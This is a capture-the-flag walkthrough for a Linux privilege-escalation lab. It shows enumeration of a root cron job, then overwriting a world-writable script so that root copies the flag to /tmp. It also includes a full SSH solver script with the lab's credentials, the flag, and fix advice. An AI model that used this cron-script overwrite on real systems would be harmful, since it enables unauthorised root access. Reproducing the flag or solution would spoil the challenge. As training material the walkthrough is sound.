<!--
  CYBERSENSEI-EH — Official Walkthrough
  Dionz Academy 2 (Root / Privilege Escalation)
  Flag format: sensei{...}
  Prerequisite: Dionz Academy 1 (User) — shell as murife
-->

---

# Dionz Academy 2: Root (!)

| Field              | Details                              |
|--------------------|--------------------------------------|
| **Category**       | `MISC`                               |
| **Difficulty**     | `Medium`                             |
| **Points**         | `500 pts`                            |
| **Author**         | `Mr. Kanyoko`                       |
| **Flag**           | `sensei{wr1t4ble_cr0n_t4ught_y0u_r00t}` |

---

## Synopsis (!)

Continuing from **Dionz Academy 1**, you already have SSH as `murife`. There is no useful sudo. Enumeration finds a root cron job that runs a **world-writable** maintenance script every minute. Overwrite it, wait for cron, and read the root flag from `/tmp`.

---

## Skills Required (!)

- Linux post-exploitation basics (`id`, `sudo -l`, filesystem enum)
- Reading `/etc/cron.d/` jobs
- Spotting dangerous permissions (`777` / world-writable)
- Waiting on a scheduled task (~1 minute)

## Skills Learned (!)

- Writable scripts executed by root cron are a classic medium privesc
- “Ops” README fluff is not the vuln — permissions + who runs the file are
- Prefer simple flag exfil over flashy payloads when the goal is a CTF flag

---

## Environment Setup (*)

**Prerequisite:** Valid session from Dionz Academy 1.

```bash
ssh -p 2022 murife@13.51.44.198
# password: d0ntrunMUr1fe
```

**Tools Used:**

| Tool | Purpose |
|------|---------|
| `id` / `sudo -l` | Confirm low privilege |
| `ls` / `cat` | Cron + script inspection |
| `printf` redirect | Overwrite writable script |
| `sleep` / poll `/tmp` | Wait for cron |

---

## Enumeration (!)

### Initial Reconnaissance (!)

Confirm who you are and that sudo is a dead end:

```bash
whoami
id
sudo -l
```

```
murife
uid=1000(murife) gid=1000(murife) groups=1000(murife)
Sorry, user murife may not run sudo on 0b12a1231762.
```

![whoami / id / sudo denied](images/r01-whoami-sudo-denied.png)

Home still has the decoy from part 1; `README_ops.txt` is low-signal flavor:

```bash
cat ~/README_ops.txt
```

```
Dionz campus lab host.
Keep your workspace tidy.
```

![README_ops.txt contents](images/r02-readme-ops.png)

### Hunting scheduled tasks (!)

List cron drop-ins — the interesting file is `dionz-maintenance`:

```bash
ls -la /etc/cron.d/
```

![/etc/cron.d listing highlighting dionz-maintenance](images/r03-cron-d-listing.png)

```bash
cat /etc/cron.d/dionz-maintenance
```

```cron
* * * * * root /opt/dionz/maintenance.sh
```

Every minute, **root** runs `/opt/dionz/maintenance.sh`.

![cron job contents](images/r04-cron-dionz-maintenance.png)

### Inspect the script path (!)

```bash
ls -la /opt/dionz/
```

```
-rwxrwxrwx. 1 root root 162 ... maintenance.sh
drwxr-xr-x. 2 root root  26 ... notes
```

![/opt/dionz listing with world-writable maintenance.sh](images/r05-opt-dionz-listing.png)

```bash
cat /opt/dionz/maintenance.sh
ls -la /opt/dionz/maintenance.sh
```

Benign cleanup of `*.tmp` under `/home/murife/workspace` — but permissions are `777`:

```
-rwxrwxrwx. 1 root root 162 ... /opt/dionz/maintenance.sh
```

![maintenance.sh contents and 777 permissions](images/r06-maintenance-perms.png)

**Key observations:**

1. No sudo for `murife`
2. Root cron every minute
3. Script is writable by everyone → intended privesc

---

## Vulnerability Analysis (!)

### Finding the Bug (!)

```text
Executor : root (via /etc/cron.d/dionz-maintenance)
Path     : /opt/dionz/maintenance.sh
Mode     : 0777 (world-writable)
```

**Root cause:** Privileged automation trusts a world-writable script (insecure permissions on a root-executed job — CWE-732).

---

## Exploitation (!)

### Step 1: Overwrite the maintenance script (!)

Replace the script so root copies the flag somewhere you can read:

```bash
printf '%s\n' \
  '#!/bin/bash' \
  'cat /root/root.txt > /tmp/rooted' \
  'chmod 644 /tmp/rooted' \
  > /opt/dionz/maintenance.sh
```

Verify:

```bash
cat /opt/dionz/maintenance.sh
ls -l /opt/dionz/maintenance.sh
```

![Overwritten maintenance.sh still world-writable](images/r07-overwrite-script.png)

### Step 2: Wait for cron (*)

The job runs once per minute. Wait up to ~60–90 seconds, then check `/tmp`:

```bash
# wait for the next cron tick
ls /tmp
# rooted
```

### Getting the Flag (!)

```bash
cat /tmp/rooted
```

**Output:**

```
sensei{wr1t4ble_cr0n_t4ught_y0u_r00t}
```

![Root flag exfiltrated to /tmp/rooted](images/r08-root-flag.png)

---

## Full Solver Script (*)

```bash
#!/usr/bin/env bash
# Dionz Academy 2; root via writable cron script
set -euo pipefail
HOST="${HOST:-13.51.44.198}"
PORT="${PORT:-2022}"

ssh -p "$PORT" "murife@$HOST" bash <<'EOS'
set -euo pipefail
printf '%s\n' '#!/bin/bash' 'cat /root/root.txt > /tmp/rooted' 'chmod 644 /tmp/rooted' > /opt/dionz/maintenance.sh
echo "[*] Waiting for cron..."
for i in $(seq 1 12); do
  if [[ -r /tmp/rooted ]]; then
    echo "[+] Flag:"
    cat /tmp/rooted
    exit 0
  fi
  sleep 10
done
echo "[-] Timed out waiting for /tmp/rooted" >&2
exit 1
EOS
```

---

## Mitigation / Lessons Learned (*)

- **Vulnerability:** World-writable script executed by root cron (CWE-732)
- **Fix:** Own as `root:root`, mode `0755` or tighter, on a path users cannot write; avoid dropping ad-hoc “maintenance hooks” without a permission review
- **Ops takeaway:** After every lab cohort, audit `/etc/cron.d` and script modes

---

## References (*)

- [HackTricks: Cron privilege escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation#scheduled-cron-jobs)
- [CWE-732](https://cwe.mitre.org/data/definitions/732.html)

---

> *"If root runs it every minute, ask who can edit it every second."*
>
> Mr. Kanyoko | CYBERSENSEI-EH
